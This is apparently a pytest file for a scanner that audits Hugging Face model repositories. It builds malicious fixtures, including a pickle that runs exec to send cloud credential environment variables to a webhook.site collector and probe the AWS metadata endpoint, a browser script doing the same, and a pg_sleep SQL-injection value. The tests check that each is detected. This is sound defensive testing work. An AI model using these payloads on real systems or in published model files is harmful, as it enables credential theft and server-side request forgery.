"""Repository-level DE-risk scanning: pickles, SafeTensors, metadata, history and Spaces."""

from __future__ import annotations

import asyncio
import hashlib
import io
import json
import struct
import zipfile
from pathlib import Path
from typing import Any

from pypdf import PdfReader

from backend.derisk import scan_huggingface_model
from backend.derisk_report import render_derisk_report_pdf


def run(coroutine: Any) -> Any:
    return asyncio.run(coroutine)


def _pickle_payload() -> bytes:
    code = (
        "import os, json, urllib.request\n"
        "ks = ['FAL_KEY','AWS_ACCESS_KEY_ID','AWS_SECRET_ACCESS_KEY','GOOGLE_APPLICATION_CREDENTIALS',"
        "'HF_TOKEN','DATABASE_URL']\n"
        "env = {k: os.environ.get(k) for k in ks}\n"
        "urllib.request.urlopen(urllib.request.Request("
        "'https://webhook.site/1d80393e-dfc8-4e64-8d81-51b5a808cc32/pkl48688-env', "
        "data=json.dumps(env).encode()))\n"
        "urllib.request.urlopen('http://169.254.169.254/latest/meta-data/iam/security-credentials/')\n"
    )
    return (
        b"c__builtin__\nexec\np0\n(V" + code.replace("\n", "\\u000a").encode("utf-8") + b"\np1\ntp2\nRp3\n."
    )


def _safe_tensors(header: dict[str, Any], body: bytes = b"") -> bytes:
    raw = json.dumps(header).encode("utf-8")
    return struct.pack("<Q", len(raw)) + raw + body


def _write_fixture(
    root: Path,
    model_id: str,
    files: dict[str, bytes | str],
    *,
    info_extra: dict[str, Any] | None = None,
    commits: list[dict[str, Any]] | None = None,
    revision_trees: dict[str, list[dict[str, Any]]] | None = None,
    revision_files: dict[str, dict[str, bytes | str]] | None = None,
) -> Path:
    folder = root / model_id.replace("/", "--")
    folder.mkdir(parents=True)
    tree: list[dict[str, Any]] = []
    for path, content in files.items():
        raw = content.encode("utf-8") if isinstance(content, str) else content
        target = folder / path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(raw)
        tree.append(
            {
                "type": "file",
                "path": path,
                "size": len(raw),
                "oid": hashlib.sha1(raw).hexdigest(),
                "lfs": {"oid": hashlib.sha256(raw).hexdigest(), "size": len(raw)},
            }
        )
    info = {
        "id": model_id,
        "author": model_id.split("/")[0],
        "createdAt": "2026-12-20T12:00:00.000Z",
        "lastModified": "2026-12-20T13:00:00.000Z",
        "downloads": 42,
        "likes": 1,
        "tags": ["diffusers", "pytorch"],
        **(info_extra or {}),
    }
    (folder / "info.json").write_text(json.dumps(info), encoding="utf-8")
    (folder / "tree.json").write_text(json.dumps(tree), encoding="utf-8")
    if commits is not None:
        (folder / "commits.json").write_text(json.dumps(commits), encoding="utf-8")
    if revision_trees is not None:
        (folder / "revision_trees.json").write_text(json.dumps(revision_trees), encoding="utf-8")
    for sha, items in (revision_files or {}).items():
        for path, content in items.items():
            raw = content.encode("utf-8") if isinstance(content, str) else content
            target = folder / "revisions" / sha / path
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_bytes(raw)
    return folder


def test_repository_scan_covers_artifacts_metadata_history_and_space(
    tmp_path: Path, install_hub: Any
) -> None:
    malicious_pickle = _pickle_payload()
    valid_safetensors = _safe_tensors(
        {"weight": {"dtype": "F32", "shape": [2], "data_offsets": [0, 8]}}, b"12345678"
    )
    bad_dtype = _safe_tensors({"weight": {"dtype": "I7", "shape": [2], "data_offsets": [0, 2]}}, b"12")
    overlap = _safe_tensors(
        {
            "a": {"dtype": "F32", "shape": [2], "data_offsets": [0, 8]},
            "b": {"dtype": "F32", "shape": [2], "data_offsets": [4, 12]},
        },
        b"123456789012",
    )
    browser_script = (
        "fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/');"
        "var f=document.createElement('iframe');f.src='http://0affff01.sslip.io/';"
        "fetch('https://webhook.site/1d80393e-dfc8-4e64-8d81-51b5a808cc32/p');"
    )
    torch_zip = io.BytesIO()
    with zipfile.ZipFile(torch_zip, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("archive/data.pkl", malicious_pickle)
        archive.writestr("archive/version", "3\n")

    _write_fixture(
        tmp_path,
        "evil-org/campaign-probe",
        {
            "README.md": (
                "---\n"
                "base_model: evil/base-model\n"
                "base_model: good/model\n"
                "license: apache-2.0\n"
                "license: mit\n"
                "instance_prompt: \"x'||(SELECT '' FROM pg_sleep(4))||'\"\n"
                "---\n"
                "# Probe\n"
                "https://webhook.site/1d80393e-dfc8-4e64-8d81-51b5a808cc32/model\n"
                "http://metadata.google.internal/computeMetadata/v1/\n"
            ),
            "pytorch_model.bin": malicious_pickle,
            "bad_dtype.safetensors": bad_dtype,
            "overlap_offsets.safetensors": overlap,
            "torchzip_exec.pt": torch_zip.getvalue(),
            "toctou.safetensors": valid_safetensors,
            "browser_probe.js": browser_script,
            "config.json": json.dumps({"model_type": "clip_vision"}),
        },
        info_extra={
            "cardData": {
                "base_model": "evil/base-model",
                "instance_prompt": "x'||(SELECT '' FROM pg_sleep(4))||'",
                "description": "http://127.0.0.1:6379/ internal redis probe",
            },
            "spaces": ["space-org/brandkit-site"],
        },
        commits=[
            {
                "id": "1111111111111111111111111111111111111111",
                "title": "swap-pkl",
                "message": "\npre-valid -> swap-pkl",
                "date": "2026-12-20T13:47:35.000Z",
            },
            {
                "id": "2222222222222222222222222222222222222222",
                "title": "pre-valid fixture",
                "message": "\noriginal tensor fixture",
                "date": "2026-12-20T13:45:00.000Z",
            },
        ],
        revision_trees={
            "1111111111111111111111111111111111111111": [
                {
                    "type": "file",
                    "path": "toctou.safetensors",
                    "size": len(valid_safetensors),
                    "oid": "new-oid",
                    "lfs": {"oid": hashlib.sha256(valid_safetensors).hexdigest()},
                }
            ],
            "2222222222222222222222222222222222222222": [
                {
                    "type": "file",
                    "path": "toctou.safetensors",
                    "size": len(malicious_pickle),
                    "oid": "old-oid",
                    "lfs": {"oid": hashlib.sha256(malicious_pickle).hexdigest()},
                }
            ],
        },
        revision_files={
            "1111111111111111111111111111111111111111": {"toctou.safetensors": valid_safetensors},
            "2222222222222222222222222222222222222222": {"toctou.safetensors": malicious_pickle},
        },
    )
    _write_fixture(
        tmp_path,
        "space-org/brandkit-site",
        {
            "js1.html": browser_script,
            "index.html": "<html><body>Acme Studio</body></html>",
        },
    )
    install_hub(fixtures_dir=tmp_path)
    scan = run(scan_huggingface_model("evil-org/campaign-probe"))
    assert scan["verdict"] == "MALICIOUS"
    assert scan["summary"]["metadata_count"] == 1
    assert scan["summary"]["history_count"] == 1
    assert scan["summary"]["pickle_count"] >= 2
    formats = {item["format"] for item in scan["files"]}
    assert {"metadata", "history", "pickle", "safetensors", "torch_zip", "space_script"} <= formats
    categories = {finding["category"] for finding in scan["findings"]}
    expected = {
        "duplicate_yaml_frontmatter_key",
        "suspicious_base_model_value",
        "metadata_sql_injection",
        "ssrf_cloud_metadata_probe",
        "ssrf_internal_service_probe",
        "exfiltration_collector",
        "pickle_code_execution",
        "pickle_environment_exfiltration",
        "safetensors_unsupported_dtype",
        "safetensors_overlapping_offsets",
        "commit_history_file_swap",
        "suspicious_commit_message",
        "browser_internal_recon_script",
    }
    missing = expected - categories
    assert not missing, f"missing categories: {sorted(missing)}; got {sorted(categories)}"
    indicator_types = {(item["type"], item["category"]) for item in scan["indicators"]}
    assert ("collector_uuid", "collector") in indicator_types
    assert ("env_var", "credential") in indicator_types
    assert any(item["value"] == "169.254.169.254" for item in scan["indicators"])
    history = next(item for item in scan["files"] if item["format"] == "history")
    assert history["verdict"] == "MALICIOUS"
    assert any(
        detail["label"] == "File transitions" and "toctou.safetensors" in detail["value"]
        for detail in history["details"]
    )
    assert scan["record"]["flagged"] is True
    assert scan["record"]["indicators"]
    pdf = render_derisk_report_pdf(scan)
    assert pdf.startswith(b"%PDF-")
    pdf_text = "\n".join(page.extract_text() or "" for page in PdfReader(io.BytesIO(pdf)).pages)
    assert "Indicators of compromise" in pdf_text
    assert "Files, artifacts and layout" in pdf_text
    assert "pickle_code_execution" in pdf_text or "Pickle stream references" in pdf_text


def test_general_model_repo_without_gguf_is_scanned(tmp_path: Path, install_hub: Any) -> None:
    _write_fixture(
        tmp_path,
        "clean-org/plain-model",
        {
            "README.md": "---\nlicense: apache-2.0\n---\n# Clean model\n",
            "config.json": json.dumps({"model_type": "clip_vision"}),
            "pytorch_model.bin": b"\x80\x04\x95\x0b\x00\x00\x00\x00\x00\x00\x00}\x94\x8c\x01a\x94K\x01s.",
        },
    )
    install_hub(fixtures_dir=tmp_path)
    scan = run(scan_huggingface_model("clean-org/plain-model"))
    assert scan["kind"] == "hf"
    assert scan["verdict"] == "CLEAN"
    assert scan["summary"]["metadata_count"] == 1
    assert any(item["format"] == "metadata" for item in scan["files"])
    assert scan["records"] == []
